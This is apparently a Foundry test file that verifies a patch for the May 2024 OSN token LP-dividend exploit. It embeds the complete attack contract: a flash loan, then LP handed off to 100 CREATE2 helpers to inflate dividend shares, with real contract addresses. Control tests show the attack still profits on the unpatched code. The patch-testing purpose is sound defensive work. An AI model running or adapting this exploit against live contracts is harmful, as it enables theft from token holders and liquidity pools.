// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {IERC20, Uni_Pair_V3, Uni_Router_V2} from "./../interface.sol";

// Patch verification for the OSN (May 2024) LP-dividend exploit.
//
// The fix (patch/fix.diff): when liquidity is removed, OSN._transfer used to set the
// receiver's dividend share to its whole current LP balance -- including LP it had just
// been handed by a plain transfer. The patched branch caps the share at the LP the
// receiver added through the router minus the LP it removed, so one LP position cannot
// be registered by many holders. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/OSN.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline (the attack uses ~250M gas, above the forked block gas limit of 140M):
// _shared/run_poc.sh 2024-05-OSN_exp --match-path test/OSN_patch.sol --disable-block-gas-limit -vv

interface IDividendTracker {
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

Uni_Pair_V3 constant POOL = Uni_Pair_V3(0x46Cf1cF8c69595804ba91dFdd8d6b960c9B0a7C4);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant OSN = IERC20(0x810f4C6AE97BCC66DA5Ae6383CC31BD3670f6d13);
IERC20 constant OSN_PAIR = IERC20(0x4EEDdCc7C8714A684311F8b01154B5686A0f612f);
IDividendTracker constant TRACKER = IDividendTracker(0x8E474Bc29fb9a884b1fc297B0b4BBC465700a571);
uint256 constant BORROW = 500_009_458_043_549_158_462_637;

/// The DeFiHackLabs attack from test/OSN_exp.sol (testExploit + pancakeV3FlashCallback),
/// moved into its own contract so it can run against both versions.
contract OSNAttacker {
    uint256 constant HELPERS = 100;

    function run() external {
        POOL.flash(address(this), BORROW, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory) external {
        OSN.approve(address(ROUTER), type(uint256).max - 1);
        USDT.approve(address(ROUTER), type(uint256).max - 1);
        OSN_PAIR.approve(address(ROUTER), type(uint256).max - 1);
        uint256 usdtBalance = USDT.balanceOf(address(this));
        for (uint256 i = 0; i < 7; i++) {
            _buy(10_000 ether, usdtBalance);
        }
        usdtBalance = USDT.balanceOf(address(this));
        uint256 osnBalance = OSN.balanceOf(address(this)) - 100 * 1_000_000_000_000_000;
        ROUTER.addLiquidity(address(USDT), address(OSN), usdtBalance, osnBalance, 0, 0, address(this), block.timestamp);
        uint256 pairBalance = OSN_PAIR.balanceOf(address(this));

        for (uint256 i = 0; i < HELPERS; i++) {
            address money = _helper(i);
            USDT.transfer(money, 1_000_000_000_000_000);
            OSN.transfer(money, 1_000_000_000_000_000);
        }
        for (uint256 i = 0; i < HELPERS; i++) {
            new OSNMoney{salt: bytes32(i)}();
        }
        for (uint256 i = 0; i < HELPERS; i++) {
            address money = _helper(i);
            OSN_PAIR.transfer(money, pairBalance);
            OSNMoney(money).addLiq(pairBalance);
        }
        ROUTER.removeLiquidity(
            address(USDT), address(OSN), OSN_PAIR.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        for (uint256 i = 0; i < 10; i++) {
            _buy(10_000 ether, usdtBalance);
            _sell(OSN.balanceOf(address(this)));
        }
        for (uint256 i = 0; i < HELPERS; i++) {
            OSNMoney(_helper(i)).cc();
        }
        USDT.transfer(address(POOL), BORROW + fee0);
    }

    function _buy(uint256 amountOut, uint256 amountInMax) internal {
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(OSN);
        ROUTER.swapTokensForExactTokens(amountOut, amountInMax, path, address(this), block.timestamp);
    }

    function _sell(uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = address(OSN);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    function _helper(uint256 i) internal view returns (address) {
        bytes32 h = keccak256(
            abi.encodePacked(bytes1(0xff), address(this), bytes32(i), keccak256(type(OSNMoney).creationCode))
        );
        return address(uint160(uint256(h)));
    }
}

/// The PoC's `Money` helper (unchanged logic).
contract OSNMoney {
    address owner;

    constructor() {
        owner = msg.sender;
        OSN_PAIR.approve(address(ROUTER), type(uint256).max - 1);
        USDT.approve(address(ROUTER), type(uint256).max - 1);
        OSN.approve(address(ROUTER), type(uint256).max - 1);
        ROUTER.addLiquidity(address(USDT), address(OSN), 100_000, 100_000, 0, 0, address(this), block.timestamp);
    }

    function addLiq(uint256 value) public {
        ROUTER.removeLiquidity(address(USDT), address(OSN), 35_524, 0, 0, address(this), block.timestamp);
        OSN_PAIR.transfer(owner, value);
    }

    function cc() public {
        ROUTER.addLiquidity(address(USDT), address(OSN), 100_000, 100_000, 0, 0, address(this), block.timestamp);
        USDT.transfer(owner, USDT.balanceOf(address(this)));
    }
}

contract OSNPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x810f4c6ae97bcc66da5ae6383cc31bd3670f6d13.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 38_474_365);
        vm.label(address(OSN), "OSN");
        vm.label(address(TRACKER), "DividendTracker");
        vm.label(address(OSN_PAIR), "USDT-OSN pair");
    }

    function _applyPatch() internal {
        vm.etch(address(OSN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// One provider (this test contract) adds real liquidity, hands the LP to a fresh helper
    /// by plain transfer, and the helper removes a sliver: returns the helper's dividend share.
    function _lpHandoff() internal returns (uint256 helperShare, uint256 providerLp) {
        deal(address(USDT), address(this), 100_000 ether);
        USDT.approve(address(ROUTER), type(uint256).max);
        OSN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(OSN);
        ROUTER.swapTokensForExactTokens(10_000 ether, 100_000 ether, path, address(this), block.timestamp);
        ROUTER.addLiquidity(
            address(USDT),
            address(OSN),
            50_000 ether,
            OSN.balanceOf(address(this)) - 2e15,
            0,
            0,
            address(this),
            block.timestamp
        );
        providerLp = OSN_PAIR.balanceOf(address(this));
        // fund the helper's dust before it is deployed, as the PoC does
        address helper = vm.computeCreate2Address(bytes32(0), keccak256(type(OSNMoney).creationCode), address(this));
        USDT.transfer(helper, 1e15);
        OSN.transfer(helper, 1e15);
        OSNMoney money = new OSNMoney{salt: bytes32(0)}(); // adds its dust liquidity; owner = this contract
        assertEq(address(money), helper);
        OSN_PAIR.transfer(address(money), providerLp);
        money.addLiq(providerLp); // removes 35,524 wei of LP, sends the rest back
        assertEq(OSN_PAIR.balanceOf(address(this)), providerLp, "LP is back with the provider");
        helperShare = TRACKER.balanceOf(address(money));
    }

    /// Control: on the original code the attack nets ~1,757.97 USDT (same fork block).
    function test_vulnerable_exploitProfits() public {
        OSNAttacker attacker = new OSNAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        assertGt(profit, 1_700 ether, "vulnerable OSN should pay the attacker");
    }

    /// Control: on the original code a helper that held the LP for one call keeps a share
    /// equal to the whole position.
    function test_vulnerable_lpHandoffInflatesShare() public {
        (uint256 helperShare, uint256 providerLp) = _lpHandoff();
        emit log_named_decimal_uint("vulnerable: provider LP", providerLp, 18);
        emit log_named_decimal_uint("vulnerable: helper dividend share", helperShare, 18);
        assertGt(helperShare, providerLp / 2, "helper registered the borrowed LP");
    }

    /// The patched contract: the same attack loses money and cannot repay the flash loan,
    /// so the whole transaction reverts; the tracker's USDT and the pair are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        OSNAttacker attacker = new OSNAttacker();
        uint256 trackerUsdt = USDT.balanceOf(address(TRACKER));
        uint256 pairUsdt = USDT.balanceOf(address(OSN_PAIR));
        uint256 trackerSupply = TRACKER.totalSupply();

        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.run();

        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(USDT.balanceOf(address(TRACKER)), trackerUsdt, "dividend pool untouched");
        assertEq(USDT.balanceOf(address(OSN_PAIR)), pairUsdt, "pair untouched");
        assertEq(TRACKER.totalSupply(), trackerSupply, "no shares registered");
    }

    /// The patched contract: LP handed over by transfer no longer counts as the helper's share.
    function test_patched_lpHandoffGivesNoShare() public {
        _applyPatch();
        (uint256 helperShare, uint256 providerLp) = _lpHandoff();
        emit log_named_decimal_uint("patched: provider LP", providerLp, 18);
        emit log_named_uint("patched: helper dividend share (wei)", helperShare);
        assertLt(helperShare, 1e6, "helper share is only its own dust LP");
    }

    /// The patch keeps honest liquidity working: adding registers the LP as dividend share,
    /// removing half lowers the share to the LP still held.
    function test_patched_addAndRemoveLiquidityTracksShare() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDT), alice, 100_000 ether);
        vm.startPrank(alice);
        USDT.approve(address(ROUTER), type(uint256).max);
        OSN.approve(address(ROUTER), type(uint256).max);
        OSN_PAIR.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(OSN);
        ROUTER.swapTokensForExactTokens(10_000 ether, 100_000 ether, path, alice, block.timestamp);
        ROUTER.addLiquidity(
            address(USDT), address(OSN), 50_000 ether, OSN.balanceOf(alice), 0, 0, alice, block.timestamp
        );
        uint256 lp = OSN_PAIR.balanceOf(alice);
        uint256 shareAfterAdd = TRACKER.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice LP", lp, 18);
        emit log_named_decimal_uint("patched: alice share after add", shareAfterAdd, 18);
        assertApproxEqRel(shareAfterAdd, lp, 0.05e18, "share follows the added LP");

        uint256 usdtBefore = USDT.balanceOf(alice);
        ROUTER.removeLiquidity(address(USDT), address(OSN), lp / 2, 0, 0, alice, block.timestamp);
        vm.stopPrank();
        uint256 lpLeft = OSN_PAIR.balanceOf(alice);
        uint256 shareAfterRemove = TRACKER.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice LP left", lpLeft, 18);
        emit log_named_decimal_uint("patched: alice share after remove", shareAfterRemove, 18);
        assertGt(USDT.balanceOf(alice), usdtBefore, "removal pays out USDT");
        assertLe(shareAfterRemove, lpLeft, "share never exceeds LP held");
        assertApproxEqRel(shareAfterRemove, lpLeft, 0.05e18, "share follows the LP still held");
    }
}
